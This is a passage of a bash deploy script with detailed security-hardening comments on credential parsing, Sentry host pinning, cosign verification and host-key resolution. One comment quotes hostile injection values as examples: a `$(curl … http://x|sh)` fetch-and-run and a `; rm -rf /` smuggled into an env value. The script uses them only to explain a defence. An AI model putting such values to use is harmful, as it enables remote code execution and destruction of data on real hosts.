#!/usr/bin/env bash
set -euo pipefail
# REFUSE TO RUN UNDER XTRACE (#7797). This script binds and expands live
# credentials (Doppler reads, registry tokens, the deploy webhook secret), and
# `set -x` traces every argument of every command — which is exactly how #7797
# printed tokens into a transcript. A prose warning cannot see `bash -x`,
# `SHELLOPTS=xtrace`, or a BASH_ENV that sets it; this can. Unconditional, not
# the conditional escape hatch: this script ACQUIRES credentials at runtime, so
# at preamble time the variables are still empty and a conditional guard would
# open and then trace the acquisition itself. Exit 78 (EX_CONFIG) — a
# misconfigured RUN, not a CLI misuse (ADR-202).
case "$-" in
  *x*) printf '[FATAL] refusing to run under xtrace: this script handles live credentials and -x would print them (see #7797)\n' >&2; exit 78 ;;
esac
if [[ "${SHELLOPTS:-}" == *xtrace* ]]; then
  printf '[FATAL] refusing to run with SHELLOPTS=xtrace: this script handles live credentials (see #7797)\n' >&2; exit 78
fi
# Job control (#3704). Isolates backgrounded jobs (the canary probe loop's
# parallel curl `&` + wait $!) into their own process groups so a stray
# PGID-targeted signal — e.g., a future operator running
# `kill -TERM -<bash_pid>` to clean up — does not also propagate into bash's
# own PGID (which it inherits from webhook.service: webhook fork-execs this
# script without setpgid). NOT load-bearing for the TERM trap below: the
# trap uses `pkill -TERM -P $$` (PPID-based), which is independent of job
# control. set -m is defense-in-depth, not the kill primitive.
set -m

# Deploy script invoked by the webhook listener (adnanh/webhook).
# The webhook sets SSH_ORIGINAL_COMMAND from the JSON payload's "command" field.
# Parses it for structured "deploy <component> <image> <tag>" format.
#
# State file protocol and reason taxonomy:
#   plugins/soleur/skills/postmerge/references/deploy-status-debugging.md
#
# Deploy state file exit_code protocol (#2205):
#   0   success
#   >0  explicit failure (see reason field)
#   -1  ci-deploy.sh is still running (EXIT_RUNNING)
#   -2  no state file exists (cat-deploy-state.sh fallback; EXIT_NO_PRIOR)
#   -3  corrupt/unparseable state (cat-deploy-state.sh future; EXIT_CORRUPT)

readonly LOG_TAG="ci-deploy"

# --- #7095: pick up the re-deliverable Doppler credential -----------------------------
# webhook.service's EnvironmentFile is /etc/default/webhook-deploy, whose DOPPLER_TOKEN was
# revoked 2026-07-30T11:19:30.614Z with no re-delivery path. This reads the re-deliverable
# sibling so the value this deploy runs on can be refreshed by a terraform apply. Later-wins:
# it overrides what the unit exported.
#
# PARSED, NOT SOURCED — and that is a security property, not a style choice.
# `. /etc/default/soleur-doppler-token` would hand the file to the BASH parser, which performs
# command substitution: a line `SENTRY_PROJECT_ID=$(curl -s http://x|sh)` executes as the
# `deploy` user, which holds NOPASSWD sudo on infra-config-install and inngest-bootstrap.sh —
# root on a host with no replacement path. An earlier revision of this block DID source it, with
# a comment claiming the installer's `envfile_shape` check made that safe. It does not: that
# check validates for systemd EnvironmentFile parseability, a DIFFERENT grammar. Measured — it
# ACCEPTS `SENTRY_PROJECT_ID=$(echo PWNED)` and `DOPPLER_TOKEN=dp.st.X; rm -rf /`, and bash then
# runs both. Three of the four values here are interpolated from var.sentry_dsn, whose regex
# capture classes admit `$`, `(`, `)` and backtick.
#
# The loop below assigns only the five keys it recognises (four exported; GITHUB_APP_DOPPLER_TOKEN
# never, see #8609 below) and never evaluates the value, so a hostile or malformed line is inert
# data rather than code. This removes the class; the
# defence-in-depth layers (the terraform plan validation on var.doppler_token and var.sentry_dsn,
# and the installer's shape rejection) remain, but nothing here depends on them being complete.
#
# `[ -r ]`-guarded and written as an `if` rather than `[ -r … ] && …`: the latter is a bare
# trailing command whose exit status is 1 when the file is absent, which under this script's
# `set -e` would abort the deploy outright rather than no-op.
#
# #7103 R1 — CRED_FILE_STATE records WHY this block did or did not run, for the
# SOLEUR_DEPLOY_INVOCATION marker emitted before the flock below. On 2026-08-01 two ci-deploy
# invocations ran 73s apart on one host with different credential environments, and nothing in
# the log said which invocation path either was. The `else` arms break that silence.
#
# absent vs unreadable are DIFFERENT diagnoses and must not share a value: absent means the
# credential was never delivered (a delivery-path defect); unreadable means it is on disk but
# this process cannot read it (a DAC/mount-namespace defect — e.g. the 640 root:deploy mode
# drifted, or webhook.service's ProtectSystem view differs from the delivering context). Those
# route to different fixes, so collapsing them into one "no credential" value would discard the
# discriminator at exactly the moment it is needed.
#
# #8609 (plan §3.1): GITHUB_APP_DOPPLER_TOKEN, the read token for the isolated soleur-github-app
# project, is read here too but is NEVER exported — the container and every child process must not
# see it; only overlay_github_app_key hands it to one `doppler` call. Reset and un-exported first,
# so an inherited value can neither be used nor leak. The three GITHUB_APP_KEY_* state fields are
# reset here too: write_state splices them into the state JSON, so an inherited value must never
# reach it (write_state also enum-checks them).
GITHUB_APP_DOPPLER_TOKEN=""
export -n GITHUB_APP_DOPPLER_TOKEN
GITHUB_APP_KEY_SOURCE=""
GITHUB_APP_KEY_FETCH=""
GITHUB_APP_KEY_PROBE=""
CRED_FILE_STATE=present
if [ -r /etc/default/soleur-doppler-token ]; then
  while IFS='=' read -r _cred_k _cred_v; do
    case "$_cred_k" in
      DOPPLER_TOKEN|SENTRY_INGEST_DOMAIN|SENTRY_PROJECT_ID|SENTRY_PUBLIC_KEY|GITHUB_APP_DOPPLER_TOKEN)
        # Skip an empty value rather than blanking a working one. `EnvironmentFile=-` tolerates
        # ABSENT and UNREADABLE but NOT empty-valued, and the installer's shape check accepts a
        # bare `KEY=` (measured), so this is the layer that actually holds that line.
        # `if`, not `[ … ] && …`: the latter is a trailing command whose exit status is 1 when
        # the value is empty, which under this script's `set -e` aborts the deploy. Exactly the
        # trap already fixed in ci-deploy-wrapper.sh — and reintroduced here on the first pass.
        if [ -n "$_cred_v" ]; then printf -v "$_cred_k" '%s' "$_cred_v"; fi
        ;;
    esac
  done < /etc/default/soleur-doppler-token
  export DOPPLER_TOKEN SENTRY_INGEST_DOMAIN SENTRY_PROJECT_ID SENTRY_PUBLIC_KEY
  unset _cred_k _cred_v
elif [ -e /etc/default/soleur-doppler-token ]; then
  # On disk but not readable by this process. NOT a delivery failure.
  CRED_FILE_STATE=unreadable
else
  CRED_FILE_STATE=absent
fi

# Sentry destination pin (#7873 Rule D drawdown). Every Sentry POST below forwards
# SENTRY_PUBLIC_KEY to "https://${SENTRY_INGEST_DOMAIN}/api/${SENTRY_PROJECT_ID}/store/", and both
# halves are env-settable. A value outside the shape Sentry issues (measured against Doppler prd,
# 2026-09-15) is dropped, which disables the best-effort Sentry arm (every site is guarded on
# `-n`) rather than sending the key to an arbitrary host; journald still carries each event.
if [[ -n "${SENTRY_INGEST_DOMAIN:-}" ]] && ! [[ "$SENTRY_INGEST_DOMAIN" =~ ^o[0-9]+\.ingest\.(de\.|us\.)?sentry\.io$ ]]; then
  logger -t "$LOG_TAG" "SENTRY_DEST_REFUSED: SENTRY_INGEST_DOMAIN is not a Sentry ingest host; Sentry events disabled for this run"
  SENTRY_INGEST_DOMAIN=""
fi
if [[ -n "${SENTRY_PROJECT_ID:-}" ]] && ! [[ "$SENTRY_PROJECT_ID" =~ ^[0-9]+$ ]]; then
  logger -t "$LOG_TAG" "SENTRY_DEST_REFUSED: SENTRY_PROJECT_ID is not numeric; Sentry events disabled for this run"
  SENTRY_PROJECT_ID=""
fi

# Image signature verification (#5933 Item 4; #6005 private-GHCR + offline rework).
# The running host pulls the app image by semver tag (ALLOWED_IMAGES); this
# cosign-verifies its signature and runs the VERIFIED DIGEST (not the tag → closes
# the tag-repoint TOCTOU). WARN mode (default) emits a discriminating Sentry event
# on any failure but NEVER blocks the deploy; the WARN→ENFORCE flip is a soak-gated
# fast-follow after a signed release is confirmed live.
#
# The app image is now a PRIVATE GHCR package (#6005), so the host authenticates via
# a scoped `read:packages` credential before pulling — which is why CI still pushes and pulls
# GHCR. The HOST side of that read was retired in #8036 1c; CI's is untouched (dual-push + the
# ADR-169 restore path).
# The verifier is a SHA-pinned distroless cosign CONTAINER (no host install). Per
# ADR-087 (Design B′) it runs `--network host` so the OCI-attached signature fetch
# rides the host's UNRESTRICTED egress — the #5046/ADR-052 container egress firewall
# is `iifname docker0`-scoped and never sees host OUTPUT, so ghcr.io stays OUT of the
# container allowlist. Trust is a LOCALLY-PINNED `trusted_root.json` mounted :ro
# (cosign-trusted-root.json, delivered out-of-band via the baked HOST-image
# host-scripts set + a running-host SSH provisioner — NEVER baked into the DEPLOY
# image, which is the artifact under verification) with `--offline` so no live
# Fulcio/Rekor/TUF egress is needed. (`--offline` is deprecated-but-frozen under the
# pinned cosign SHA — SOLEUR-DEBT below ties migration to the next SHA bump.)
# Identity is pinned to the reusable release workflow on main ONLY — an intra-repo branch/tag
# signature must NOT verify (a loose `refs/(heads|tags)/.+` would accept attacker-branch RCE).
# #8609 (CTO ruling (b)): rc 0 from this verify is what hands the GitHub App key to an image, so
# the SAN alone is not enough — it names the REUSABLE workflow's ref, which a branch run satisfies
# by calling `reusable-release.yml@main`, and the former `refs/tags/v[0-9].+` arm admitted any
# `v*` tag a branch can push. COSIGN_WORKFLOW_REF / COSIGN_WORKFLOW_REPOSITORY add the verifier-side
# pin on the CALLER's run: Fulcio's GitHub Workflow Ref (OID 1.3.6.1.4.1.57264.1.6) and Repository
# (…1.5) extensions, compared exactly by cosign v3.1.1 (`--certificate-github-workflow-ref`,
# `--certificate-github-workflow-repository`; pkg/cosign/verify.go validateCertExtensions). One
# verify serves both the deploy and the key decision. Accepted consequence: an image signed only
# from a tag ref now reads as unverified (rc 3 in WARN: it runs, with NO App key; ENFORCE aborts).
# SOURCE (#8714 step 5.3b-iii): gcr.io/projectsigstore is the Sigstore project's own registry and
# serves the SAME manifest digest as the former ghcr.io/sigstore/cosign/cosign ref — same image ID,
# same bytes (measured 2026-09-28: an anonymous pull under COSIGN_ANON_CONFIG runs v3.1.1 and both
# refs resolve to one local image). The move retires this host's last ghcr.io pull; the digest pin,
# not the registry, is the trust anchor. A pull failure from gcr.io classifies as cosign_absent below.
readonly COSIGN_IMAGE="gcr.io/projectsigstore/cosign@sha256:57c0e93a829ae213ab4273b5bd31bc24812043183040882d7cc215a12b5a6870" # v3.1.1
readonly COSIGN_IDENTITY_REGEXP='^https://github\.com/(jikig-ai|soleur-ai)/soleur/\.github/workflows/reusable-release\.yml@refs/heads/main$'
readonly COSIGN_WORKFLOW_REF="refs/heads/main"
readonly -a COSIGN_WORKFLOW_REPOSITORIES=("jikig-ai/soleur" "soleur-ai/soleur")
readonly COSIGN_OIDC_ISSUER='https://token.actions.githubusercontent.com'
IMAGE_VERIFY_MODE="${IMAGE_VERIFY_MODE:-enforce}" # enforce (default since #6129, after the #6122 zot soak) | warn (override only)
# #6129: fail CLOSED on anything but the two known values. The consumers test `== "enforce"`, so a
# typo such as `ENFORCE` or `enfrce` would otherwise run in warn mode without a word.
case "$IMAGE_VERIFY_MODE" in enforce|warn) ;; *) IMAGE_VERIFY_MODE=enforce ;; esac
readonly IMAGE_VERIFY_MODE
# SOLEUR-DEBT(#6005): cosign `--offline` is deprecated (removed in cosign v4). It is
# inert under the pinned SHA (v3.1.1). Upgrade trigger: the next COSIGN_IMAGE SHA
# bump — migrate to the `--bundle`+`--trusted-root` new-bundle-format path (verify
# it exists on the target version first; v3.1.1 `verify` has neither `--bundle` nor
# `--new-bundle-format`). See ADR-087.
# Host paths for the private-GHCR pull credential + the pinned offline trust root.
#
# #6565 (EROFS repair): `docker login` persists creds to $DOCKER_CONFIG/config.json. The old
# default $HOME/.docker (/home/deploy/.docker) sits under webhook.service's ProtectHome=read-only
# mount and is NOT in its ReadWritePaths, so the login AUTHENTICATES but cannot PERSIST the cred
# → EROFS ("error saving credentials"; measured on both web hosts: class=cred_store
# kw=errsaving,erofs, errno_chars=22). `docker pull` survived only off the boot-baked auths entry
# (a latent trap: broken on the next rotation/fresh boot that needs a working login). Relocate the
# config dir onto /mnt/data — already a ReadWritePath, already mounted — per the 2026-04-06
# ProtectHome-relocate precedent (which names ~/.docker as the offender class and argues AGAINST
# punching a home write-hole). `docker login` with no --config honors DOCKER_CONFIG as the config
# *directory*, so exporting it relocates ALL login sites (GHCR prelude, zot gate, refetch-relogin)
# and the cosign :ro mount at once. DEPLOY_DOCKER_CONFIG_DIR stays overridable for tests.
readonly DEPLOY_DOCKER_CONFIG_DIR="${DEPLOY_DOCKER_CONFIG_DIR:-/mnt/data/deploy-docker}"
export DOCKER_CONFIG="$DEPLOY_DOCKER_CONFIG_DIR"
# Fail-soft: a transient mkdir/chmod must not `set -e`-abort the deploy — a resulting login
# failure is then NAMED by the existing _login_kw/_login_hatch telemetry (kw=enoent, distinct
# from the old erofs). /mnt/data is itself a ReadWritePath, so if the block volume is unmounted
# the write fails safe onto the root fs (login still works; per-deploy re-login self-heals).
mkdir -p "$DOCKER_CONFIG" 2>/dev/null || true
chmod 700 "$DOCKER_CONFIG" 2>/dev/null || true
# The config FILE is written by `zot_gate_and_login` (the zot pull auth) and mounted :ro into the
# ephemeral cosign verifier for the `.sig` fetch. ADR-087's content contract — an INLINE
# `auths.<registry>.auth` entry, NEVER a credStore/credHelpers indirection (the distroless cosign
# image has no credential helper; an indirection silently UNAUTHORIZEs the .sig fetch) — still
# governs whatever entry is in it. The SYMBOL NAME is a fossil: #8036 1c retired the host-side
# GHCR login that used to write the ghcr.io entry, and `sweep_stale_registry_auth` now removes
# any such entry left over, so the only auth this file carries in steady state is zot's. The
# rename to a truthful name was weighed and CUT (no property, 9 sites here plus its test, and an
# ADR amendment that existed only because of the rename) — this comment is the fix. Single source of truth: DERIVE the mount-READ path from the exported
# DOCKER_CONFIG so the login-WRITE path ($DOCKER_CONFIG/config.json) and the cosign mount-READ
# path can never be split by an independent override.
readonly GHCR_DOCKER_CONFIG="${DOCKER_CONFIG}/config.json"
# The trusted root reaches the host via the baked HOST-image host-scripts set (fresh
# hosts) + terraform_data.cosign_trusted_root SSH delivery (running host) — see
# server.tf. It is NEVER baked into the DEPLOY image (circular trust).
readonly COSIGN_TRUSTED_ROOT_HOST="${COSIGN_TRUSTED_ROOT_HOST:-/etc/soleur/cosign-trusted-root.json}"

# Self-hosted zot registry (#6122/ADR-096). The pull path uses zot ONLY when it is
# confirmed-configured-and-live (see zot_gate_and_login). zot was provisioned and backfilled
# before the 2026-07-17 cutover, so ZOT_REGISTRY_URL is set in Doppler prd; if it is ever
# absent, or the gate otherwise misses, ZOT_ACTIVE stays 0 — and since #8036 1c that is
# terminal, not a fall-through (wg-dark-launch-deploy-gates). zot serves plain HTTP on the private net (cosign digest-
# pinning is the integrity guard, not TLS — Phase-0 spike), so cosign verify of a
# zot-pulled digest needs --allow-insecure-registry (Edge B). ZOT_REGISTRY_URL is fetched
# from Doppler at runtime by zot_gate_and_login (test-overridable); it is NOT readonly.
ZOT_REGISTRY_URL="${ZOT_REGISTRY_URL:-}"           # e.g. 10.0.1.30:5000 (schemeless host:port); empty ⇒ zot disabled
ZOT_ACTIVE=0                                        # set to 1 by zot_gate_and_login iff /v2/ probe + pull login both succeed
readonly ZOT_PROBE_TIMEOUT="${ZOT_PROBE_TIMEOUT:-3}" # seconds for the /v2/ reachability probe
# #7095: WHY the gate's outcome is a global rather than a return code. `zot_gate_and_login` is
# invoked as a BARE STATEMENT under `set -euo pipefail`, so any non-zero return from it is a NEW
# ABORT PATH — and an abort path on the credential-recovery path itself would break deploys for a
# reason unrelated to the credential. The gate therefore keeps returning 0 always (its documented
# fail-open contract) and reports WHICH outcome it took here.
#   dark             — nothing to ask with; genuinely pre-provisioning (the ONLY state that may
#                      still claim that wording)
#   cred_read_failed — a DOPPLER_TOKEN was present and the read still produced nothing: the host
#                      cannot read its own credential source
#   probe_unreachable / login_failed / active — as before
ZOT_GATE_STATUS="dark"
readonly DOPPLER_GET_TIMEOUT="${DOPPLER_GET_TIMEOUT:-45}"   # per-attempt cap on one `doppler secrets get`

# Sentinel exit codes persisted in STATE_FILE. Consumed by cat-deploy-state.sh
# and the GitHub Actions "Verify deploy script completion" step. Keep in sync
# with the case statement in .github/workflows/web-platform-release.yml.
readonly EXIT_RUNNING=-1
readonly EXIT_NO_PRIOR=-2

# Minimum free disk space required before starting a deploy (image pull +
# extraction headroom). 5GB expressed in KB to match `df --output=avail`.
readonly MIN_DISK_KB=$((5 * 1024 * 1024))  # 5GB for image pull + extraction

# Container memory caps (#5417). The prod container ran with NO --memory cap on
# an 8GB cx33: heavy concurrent Claude-eval crons drove HOST RAM pressure → the
# HOST kernel OOM-killed an arbitrary victim (possibly dockerd / inngest-server
# / the firewall resolver, NOT necessarily the Node process) → --restart
# unless-stopped churned the container ~10-60x/day, killing in-flight crons and
# flushing the DOCKER-USER egress jump. Capping --memory converts that into a
# DETERMINISTIC cgroup-OOM that kills only this container, sparing the rest of
# the host. Derivation + sizing rationale in ADR-062 and the #5417 plan (AC1).
#
# The cap is a STARTING value bounded by the deploy-window constraint
# (canary + prod run concurrently): CANARY_MEMORY_CAP + PROD_MEMORY_CAP +
# host_overhead must stay under 8GB. The container-restart-monitor's cgroup-OOM
# classification is the post-merge feedback signal to RAISE PROD_MEMORY_CAP if a
# legitimate concurrent-cron peak exceeds it (the AC2 cap-too-low regression).
# All three are env-overridable so that tuning is a Doppler/deploy-env change,
# not a code edit. --memory-swap == --memory disables swap growth (cloud-init
# configures no swap). PROD_NODE_MAX_OLD_SPACE_MB is set BELOW the cgroup cap so
# V8 hits a clean heap-exhaustion error before the opaque cgroup SIGKILL.
readonly PROD_MEMORY_CAP="${PROD_MEMORY_CAP:-4096m}"
readonly CANARY_MEMORY_CAP="${CANARY_MEMORY_CAP:-1536m}"
readonly PROD_NODE_MAX_OLD_SPACE_MB="${PROD_NODE_MAX_OLD_SPACE_MB:-3072}"
# The canary fires no crons (it only serves the deploy probe set), so its heap
# ceiling is well below its 1536m cgroup cap — set so a canary OOM is a clean V8
# error, not an opaque cgroup SIGKILL that fails the deploy with a cryptic signal.
readonly CANARY_NODE_MAX_OLD_SPACE_MB="${CANARY_NODE_MAX_OLD_SPACE_MB:-1152}"

# Plugin bind-mount target. Test harness overrides via env so the seed block
# writes under a tmpdir instead of /mnt/data (which the GH runner cannot create)
# — paired with PLUGIN_MOUNT_DIR_ALLOW_UNSAFE=1, the harness-only opt-out of the
# mount shape guard that runs before the seed's container-side `find -delete`.
PLUGIN_MOUNT_DIR="${PLUGIN_MOUNT_DIR:-/mnt/data/plugins/soleur}"

# Host-side LUKS root for per-container-generation worktrees & session transcripts (#13365).
# Test harnesses override WORKTREE_HOST_ROOT under a tmpdir paired with WORKTREE_HOST_ROOT_ALLOW_UNSAFE=1
# and a findmnt mock via FINDMNT_BIN or PATH.
WORKTREE_HOST_ROOT="${WORKTREE_HOST_ROOT:-/mnt/data/worktrees}"
WORKTREES_LUKS_EXPECTED_SOURCE="${WORKTREES_LUKS_EXPECTED_SOURCE:-/dev/mapper/workspaces}"
FINDMNT_BIN="${FINDMNT_BIN:-findmnt}"
WORKTREE_HOST_ROOT_ALLOW_UNSAFE="${WORKTREE_HOST_ROOT_ALLOW_UNSAFE:-0}"

# -----------------------------------------------------------------------------
# Host identity (#5274 Phase 3, ADR-068)
# -----------------------------------------------------------------------------
# Each web host injects its OWN stable infra id into the container as
# SOLEUR_HOST_ID — since #12910 the per-user worktree write-lease's FALLBACK placement
# id (used when SOLEUR_HOST_KEY below does not verify; host-identity.ts:resolveHostId
# fail-loud-THROWS in prod when neither is usable) and the host's telemetry id. Resolved ON-HOST from the Hetzner metadata service
# (the hcloud_server id — the SAME value terraform knows), with /etc/machine-id as
# a reboot-stable fallback; NEVER a per-container hostname (that would self-lock
# each recreate-deploy out of its own worktree). Best-effort: at flag-off the
# container never calls resolveHostId(), so an empty value is harmless; when 3.D
# flips the flag an unresolvable id fails the canary loud (the intended posture).
# Test harness overrides via SOLEUR_HOST_ID_METADATA_URL / SOLEUR_HOST_ID_OVERRIDE.
resolve_host_id() {
  if [[ -n "${SOLEUR_HOST_ID_OVERRIDE:-}" ]]; then
    printf '%s' "$SOLEUR_HOST_ID_OVERRIDE"
    return 0
  fi
  local url="${SOLEUR_HOST_ID_METADATA_URL:-http://169.254.169.254/hetzner/v1/metadata/instance-id}"
  local id
  id=$(curl --disable --noproxy '*' -sf --max-time 3 "$url" 2>/dev/null || true)
  if [[ "$id" =~ ^[0-9]+$ ]]; then
    printf 'hetzner-%s' "$id"
    return 0
  fi
  id=$(tr -d '[:space:]' < /etc/machine-id 2>/dev/null || true)
  if [[ -n "$id" ]]; then
    # HASHED, never raw: machine-id(5) says the value "should be considered confidential and
    # must not be exposed in untrusted environments" — systemd's own guidance is to hash it
    # per-application (sd_id128_get_machine_app_specific). This fallback now reaches an HTTP
    # response body and journald -> Vector -> Better Stack (a third-party vendor), which the
    # ci-deploy.sh original never did. Hashing is LOSSLESS here: host_id only ever needs to be
    # STABLE and COMPARABLE (same-host vs different-host), never reversible.
    printf 'machine-%s' "$(printf '%s' "$id" | sha256sum | cut -c1-12)"
    return 0
  fi
  return 1
}
HOST_ID="$(resolve_host_id || true)"
readonly HOST_ID

# SOLEUR_HOST_KEY (#12910) — the host's var.web_hosts key (`web-1`, `web-2`), the
# id the worktree write-lease places this host under and the key SOLEUR_HOST_ROSTER
# is keyed by. HOST_ID above is now the FALLBACK lease id (used when the key does not
# verify) and telemetry: the Hetzner instance id changes on every replace, so keying
# the lease by it split the roster key from the lease id.
# Derived from the metadata `hostname` (the Terraform `name`) by inverting server.tf's
# `each.key == <the special key, today web-1> ? "soleur-web-platform" : "soleur-${each.key}"`
# exactly: soleur-web-platform -> web-1; soleur-web-1 is never web-1's name; any other
# soleur-<k> -> <k>; anything else is unmapped. The result must match the key regex.
# web-hosts-generic.test.sh C8 round-trips every var.web_hosts key through this body.
# The app accepts the key only when the roster maps it to its own private IP
# (host-identity.ts describeHostIdentity, CTO ruling T1), so a wrong key degrades
# to HOST_ID, never to a peer's key. Tests point SOLEUR_HOST_KEY_METADATA_URL at a
# file:// fixture and SOLEUR_HOST_KEY_RETRY_SLEEP at 0.
# Prints the key (rc 0) or nothing with a reason rc: 1 metadata_unreachable (3 failed
# reads), 2 name_unmapped (incl. an answered empty body), 3 name_reserved
# (soleur-web-1), 4 key_malformed. host_key_fallback_reason maps the rc.
resolve_host_key() {
  local url="${SOLEUR_HOST_KEY_METADATA_URL:-http://169.254.169.254/hetzner/v1/metadata/hostname}"
  local name="" key="" try read_ok=0
  # Retry only a FAILED read (transient metadata outage); an answered empty body is final.
  # --disable --noproxy '*' (ADR-280): no ~/.curlrc and no ambient proxy may answer the
  # link-local metadata read.
  for try in 1 2 3; do
    if name="$(curl --disable --noproxy '*' -sf --max-time 3 "$url" 2>/dev/null)"; then read_ok=1; break; fi
    name=""
    if [[ "$try" -lt 3 ]]; then sleep "${SOLEUR_HOST_KEY_RETRY_SLEEP:-1}"; fi
  done
  [[ "$read_ok" -eq 1 ]] || return 1
  name="$(printf '%s' "$name" | tr -d '[:space:]')"
  case "$name" in
    soleur-web-platform) key="web-1" ;;
    soleur-web-1) return 3 ;;
    soleur-?*) key="${name#soleur-}" ;;
    *) return 2 ;;
  esac
  [[ "$key" =~ ^[a-z][a-z0-9-]{0,30}$ ]] || return 4
  printf '%s' "$key"
}
host_key_fallback_reason() { # <resolve_host_key rc> -> a closed reason token
  case "$1" in
    1) printf 'metadata_unreachable' ;;
    2) printf 'name_unmapped' ;;
    3) printf 'name_reserved' ;;
    4) printf 'key_malformed' ;;
    *) printf 'unknown' ;;
  esac
}
HOST_KEY_RC=0
HOST_KEY="$(resolve_host_key)" || HOST_KEY_RC=$?
readonly HOST_KEY HOST_KEY_RC

# The key the RUNNING container had VERIFIED, from its `docker inspect` Config.Env JSON
# array on stdin (CTO ruling T3a). Mirrors the host-identity.ts describeHostIdentity rule
# (last entry wins, as at process start): a trimmed SOLEUR_HOST_KEY matching HOST_KEY_RE
# whose SOLEUR_HOST_ROSTER entry (a JSON object, non-empty string values) equals the
# trimmed SOLEUR_HOST_PRIVATE_IP (not empty, not 0.0.0.0, as readHostPrivateIp). Prints
# that key or nothing. Three places where jq and JavaScript differ by default are pinned
# to the JS side:
# - `ws` is String.prototype.trim's set (WhiteSpace + LineTerminator), not jq's `\s`, which
#   adds U+0085 and drops U+FEFF.
# - A null Env reads as no key, not as a jq error.
# - The roster must be text JSON.parse accepts: fromjson also admits NaN, Infinity and
#   leading zeros, which JSON.parse rejects for the whole roster. A roster both reject
#   (e.g. a trailing comma) reads as {} through the `try`, never a jq error.
# One known difference is left: a string holding a lone-surrogate escape (\ud800) is
# accepted by JSON.parse and refused here. It fails safe (a deploy of a verified host aborts
# key_unverifiable) and needs a roster no one writes: the values are hand-kept IPs.
# The key regex here is the fifth copy of the var.web_hosts key shape (web-hosts-generic.test.sh
# C8 pins all five). test/fixtures/host-key-verify-cases.json drives both this body
# (ci-deploy.test.sh HKV rows, graded on output AND exit status) and the TypeScript rules
# (host-identity.test.ts), so the tabled cases cannot drift apart.
host_key_running_verified() {
  jq -r '
    def ws: "[\u0009-\u000d    -     　﻿]";
    def trim: sub("^" + ws + "+"; "") | sub(ws + "+$"; "");
    def lastv($n): [ (. // [])[] | select(type == "string" and startswith($n + "=")) ] | last
      | if . == null then "" else .[($n | length) + 1:] end;
    def jsonparse_ok: gsub("\"([^\"\\\\]|\\\\.)*\""; "")
      | test("^([ \t\n\r{}\\[\\]:,]|true|false|null|-?(0(?![0-9])|[1-9][0-9]*)(\\.[0-9]+)?([eE][+-]?[0-9]+)?)*$");
    (lastv("SOLEUR_HOST_KEY") | trim) as $k
    | (lastv("SOLEUR_HOST_PRIVATE_IP") | trim) as $ip
    | (lastv("SOLEUR_HOST_ROSTER") | trim) as $raw
    | (if $raw == "" or ($raw | jsonparse_ok | not) then {} else (try ($raw | fromjson) catch {}) end) as $parsed
    | (if ($parsed | type) == "object" then $parsed else {} end) as $roster
    | if ($k | test("^[a-z][a-z0-9-]{0,30}$")) and $ip != "" and $ip != "0.0.0.0"
         and (($roster[$k] | type) == "string") and ($roster[$k] | length) > 0
         and $roster[$k] == $ip
      then $k else "" end'
}

# T3 / T3a stickiness (#12910): a host whose running prod container had VERIFIED a key
# must deploy under the SAME key. A metadata outage or a rename would otherwise move
# every live lease to a new id mid-life (the incident this key exists to end). The
# running container is the last-good record: no on-host state file, nothing to go stale
# across a replace (a replaced host has no running container). Only a VERIFIED running
# key pins: Config.Env merges the Doppler --env-file entries with the -e ones, so a
# container started without our -e (every pre-#12910 container, the cloud-init
# first-boot one) could otherwise show a stray fleet-wide Doppler SOLEUR_HOST_KEY as
# its key and lock every later deploy out; and a key the app rejected never placed a
# lease, so blocking on it would only remove the agent-runnable recovery (fix the
# roster, redeploy). Call directly (never as `x=$(...)`): it sets HOST_KEY_RUNNING.
# rc 0 continue; abort before the canary on 1 key_change (verified running key, new
# key differs), 2 key_lost (verified running key, new key empty), 3 inspect_failed (a
# docker error other than "no such container": never read as "no container").
# host_key_abort_reason maps the rc. Only stdout is parsed: a docker CLI warning on a
# SUCCESSFUL inspect (e.g. "WARNING: Error loading config file") goes to stderr and must
# not reach jq, or every deploy on the host would abort inspect_failed. stderr is read
# only on failure, by a second identical inspect, and matched case-insensitively. No
# mktemp (see this file's WHY NO `mktemp` note). `200>&-` closes the FD-200
# deploy lock (#5062); like every other inspect in this script it has no timeout.
host_key_sticky_check() {
  local out="" err="" rc=0
  HOST_KEY_RUNNING=""
  out="$(docker inspect --type container --format '{{json .Config.Env}}' soleur-web-platform 2>/dev/null 200>&-)" || rc=$?
  if [[ "$rc" -ne 0 ]]; then
    err="$(docker inspect --type container --format '{{json .Config.Env}}' soleur-web-platform 2>&1 >/dev/null 200>&-)" || true
    case "${err,,}" in
      *"no such container"* | *"no such object"*) return 0 ;;
    esac
    return 3
  fi
  HOST_KEY_RUNNING="$(host_key_running_verified <<<"$out" 2>/dev/null)" || { HOST_KEY_RUNNING=""; return 3; }
  [[ -n "$HOST_KEY_RUNNING" ]] || return 0
  [[ -n "$HOST_KEY" ]] || return 2
  [[ "$HOST_KEY_RUNNING" == "$HOST_KEY" ]] || return 1
  return 0
}
host_key_abort_reason() { # <host_key_sticky_check rc> -> key_change | key_lost | inspect_failed
  case "$1" in
    1) printf 'key_change' ;;
    2) printf 'key_lost' ;;
    *) printf 'inspect_failed' ;;
  esac
}

# CTO ruling (#12910 round 2, Q1): the sticky check above compares key STRINGS, but the lease id
# is the key only if the NEW container can verify it. A late private NIC (PROXY_BIND empty) or a
# drifted Doppler roster would keep the string and still move every live lease to HOST_ID. So,
# after the env-file is final and before the canary, the next prod container's env is synthesized
# in the prod run's order (the --env-file lines, then the prod `-e SOLEUR_HOST_KEY=$HOST_KEY` and
# `-e SOLEUR_HOST_PRIVATE_IP=$PROXY_BIND`; last entry wins, as in docker) and put through the same
# host_key_running_verified rule. The env holds prd secrets: it is only ever piped, never printed,
# logged or traced. ci-deploy.test.sh pins the two `-e` tokens to the prod run's lines.
host_key_next_env_json() { # <env-file> -> the next prod container's env as a JSON array (stdout)
  { grep -E '^[A-Za-z_][A-Za-z0-9_]*=' "$1" || true
    printf 'SOLEUR_HOST_KEY=%s\n' "$HOST_KEY"
    printf 'SOLEUR_HOST_PRIVATE_IP=%s\n' "$PROXY_BIND"
  } | jq -R -s -c 'split("\n") | map(select(length > 0))'
}
# rc 0 continue (no verified running key, or the next env verifies the same key); 1 abort
# key_unverifiable (the next env would not verify the running key, including a jq failure:
# fail closed, the old container keeps serving). Uses HOST_KEY_RUNNING from host_key_sticky_check.
host_key_next_check() { # <env-file>
  local next="" rc=0
  [[ -n "${HOST_KEY_RUNNING:-}" ]] || return 0
  next="$(host_key_next_env_json "$1" | host_key_running_verified 2>/dev/null)" || rc=$?
  [[ "$rc" -eq 0 && "$next" == "$HOST_KEY_RUNNING" ]] || return 1
  return 0
}

# Closed-grammar lines, keys and fixed tokens only (never the raw metadata hostname). One
